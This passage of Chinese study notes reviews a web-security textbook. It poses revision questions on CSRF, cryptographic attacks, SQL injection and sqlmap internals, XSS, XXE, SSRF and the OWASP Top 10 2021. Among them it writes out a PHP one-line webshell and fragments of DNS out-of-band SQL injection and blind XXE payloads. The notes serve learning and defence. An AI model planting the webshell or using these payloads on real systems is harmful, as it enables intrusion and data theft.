4. **权限不合理有哪两类场景？** CVE-2021-42013 涉及 Apache 的哪几个版本、`ap_normalize_path` 的两次修复分别堵住了什么？为什么"降权失败"必须写在 `finally` 里？
5. **CSRF 的三大特征是什么？** 4 种防御方案（同源策略 / Token / 接口设计 / 双重 Cookie）各自的原理与局限？`Samesite` 的 Lax / Strict / None 与"双重 Cookie"是什么关系？

### 第二篇 密码学与随机性（讲 06-11）

6. **加密失败的 5 类场景与 5 层防御是什么？** RSA 低加密指数攻击为什么"低指数"危险、`openssl rsa -pubin -text -modulus` 与 `gmpy2.iroot` 在其中扮演什么角色？为什么 PKCS#1 v1.5 与 ECB 模式被点名禁止？
7. **编码 / 加密 / 转义三者区别是什么？** 宽字节注入中 `addslashes` + `\x5C` + `\xC4` 为什么能凑出 `腬`？CVE-2021-42574 用的是哪几个 Unicode 双向控制字符？
8. **数字证书的信任链是怎么工作的？** 为什么说"证书信任链的不正确回溯"会带来风险、`X509_V_ERR_SELF_SIGNED_CERT_IN_CHAIN` 这个 bug 说明了什么？
9. **工程实践中的 5 类密码学风险是什么？** 生日攻击的公式与结论数字（`p(n,h)=1-e^{-n(n-1)/2h}`、`n(0.5,H)=1.1774\sqrt{h}`）还记得吗？DES、全零 IV、NoPadding 各自的问题是什么？
10. **PRNG 与 CPRNG 的区别？** CVE-2019-10908 中 48 bit 种子是怎么被爆破的（13.95s / 10^8 → 451 天 → 并行优化到 3.5 天）？各语言的 CPRNG 分别叫什么？
11. **彩虹表与 HASH chain 的关系？** `rtgen / rtsort / rcrack` 三步分别做什么（参数与主频数字能复述吗）？加盐的 3 个层次是什么？

### 第三篇 注入攻防与自动化工具（讲 12-20）

12. **6 种 **SQL注入** 技巧分别适用于什么场景？** 特别要能说出：时间盲注为什么用"平均时间 + 7×标准差"作阈值、DNS 带外注入的 `load_file(concat('\\\\',...))` 结构、以及 4 种防御（参数化 / 存储过程 / 白名单 / 转义）的优先级。
13. **sqlmap 的整体骨架能否口述？** 从 `main()` → `init()` → `start()` → `checkWaf` → `queryPage`/`_comparison` → `heuristicCheckSqlInjection` → `checkSqlInjection`，每一步做什么；页面相似度 0.5 阈值与 `REFLECTED_VALUE_MARKER` 的作用是什么？
14. **命令注入与代码注入 / Eval 注入的区别？** 各语言危险 API 表能否默写？一句话木马 `<?php @eval($_POST['attack']);?>` 与 Eval 注入是同一类吗？
15. **失效的输入检测有哪 6 种？** 能否说出 **WAF 绕过的 9 种方式**及它们共同的**核心思想**？ReDoS 的路径数量级（16 → 65536）与安全狗 V4.0 的 `/*!14400...*/` 组合载荷分别说明什么？

### 第四篇 前端攻防与内容注入（讲 21-24）

16. **XSS 三类的区别？** 能否回答：DOM 型为什么能绕 WAF？`<p>` 标签限制怎么用闭合绕过？四类危害（盗 cookie / 按键记录 / 广告 / 跳转）各自的载荷长什么样？
17. **XSS 的检测与防御？** XSStrike 的 `Confidence`（0-10）与 `Efficiency`（>90）各代表什么？黑名单 / 白名单 / 输出编码 / 安全标签选择的局限分别是什么？突变 XSS 与 CSP 的定位？
18. **XXE 是怎么形成的？** 能否从 XML → DTD → 内部实体 → 外部实体 → 参数实体（`%d`）推一遍，并写出**盲注的两条路**（OOB 外带、报错回显 `file:///nonexistent/%file;`）？XXE 为什么能转成 **SSRF**？

### 第五至七篇 与附录（讲 25-36 + 导读）

19. **业务逻辑漏洞为什么扫不出来？** 能否举出书中两个实例（改单价 `price=133700 → 1`、转账负数金额）并说明"两个关键"抵御原则？信息泄露的 4 类示例与 3 类成因是什么？账户体系三部分（OAuth / 访问控制 / 身份验证）各自的漏洞成因与防御？
20. **配置、会话、供应链、SSRF、自动化五块收尾**：① Apache `AddHandler`、Nginx CRLF、Tomcat CVE-2017-12615 三个配置问题的触发条件；② session 与 JWT 各自的安全隐患与修复；③ 5 个安全响应头的作用；④ SolarWinds 事件的时间、版本、技术手段；⑤ SSRF 的两个成因与两类绕过；⑥ Crawler 与 Fuzzing 的分工；⑦ 渗透测试四阶段；⑧ **OWASP Top 10 2021 十项的编号与名称，以及相对 2017 版的"三升三降三新增"**。

> [!warning] 全书三条贯穿性结论（最高优先级）
> 1. **漏洞挖掘黄金法则**：先理解设计与最佳实践以判断"可能存在什么漏洞"，再理解执行逻辑以缩小攻击向量空间；
> 2. **注入的本质**：**数据段与指令段混淆**——SQL 注入、命令注入、XSS、XXE 都是同一个本质在不同解释器上的投影；
> 3. **扫描器的边界**：A01（失效的访问控制）与 A02（加密失败）上升为前两位，因为它们都是**非代码层技术性漏洞**，是传统扫描器难以发现的风险种类——这正是人工测试的价值。

## 相关笔记

> [!note] 本笔记涉及的核心术语（双链）
> - 注入类：**SQL注入**、**命令注入**、**XSS**、**XXE**、**CRLF注入**、**模板注入**
> - 权限与会话：**CSRF**、**SSRF**、**越权**、**会话固定**、[[OAuth]]、**JWT**、**单点登录**
> - 文件与包含：**路径穿越**、**文件上传绕过**、**文件包含**
> - 密码学：**RSA**、**数字证书**、**弱随机数生成器**、**彩虹表**、**加盐**、**弱编码**
> - 其他：**反序列化漏洞**、**ReDoS**、**敏感数据泄露**、**业务逻辑漏洞**、**WAF绕过**、**同源策略**、**CSP**、**DevSecOps**

> [!info] 建议串联阅读（同主题横向对照）
> - **注入家族**：讲 12-13（SQL 注入技法）→ 讲 14-17（sqlmap 实现）→ 讲 18（命令注入）→ 讲 21-23（XSS）→ 讲 24（XXE）。共同骨架：**识别可控输入 → 探测过滤 → 构造载荷 → 观察响应差异**。
> - **"无回显怎么办"专题**：讲 13（DNS 带外 / 时间盲注）→ 讲 18（命令盲注）→ 讲 24（XXE 盲注 OOB）→ 讲 33（Blind SSRF）。共同解法：**带外通道 + 时间/长度侧信道**。
> - **"代码没错也沦陷"专题**：讲 25（业务逻辑）→ 讲 26（信息泄露）→ 讲 28（安全配置错误）→ 讲 31（过时组件）→ 讲 32（供应链完整性）。共同点：**都不在语法层**。
> - **自动化主线**：讲 14-17（sqlmap 内部）→ 讲 34（Crawler + Fuzzing = DAST）→ 讲 35-36（编排 / 低代码平台）。共同骨架：**发现攻击面 → 生成测试用例 → 判定响应 → 沉淀为可复用流水线**。

> [!warning] 复习时请重点回看原书图表（本笔记已用 `[!info]` 逐处标注）
> 建议按图复习的位置：第 242 页（WAF 绕过 9 种）、第 249 页（`^(a+)+$` 的 NFA）、第 255 页（失效输入检测脑图）、第 259 页（XSS 三种类型）、第 269 页（XSS 四种危害）、第 321 页（OAuth 六阶段）、第 368 页（基于 session 的认证）、第 371 页（JWT 三段结构）、第 462 页（OWASP Top 10 2021 总结）。




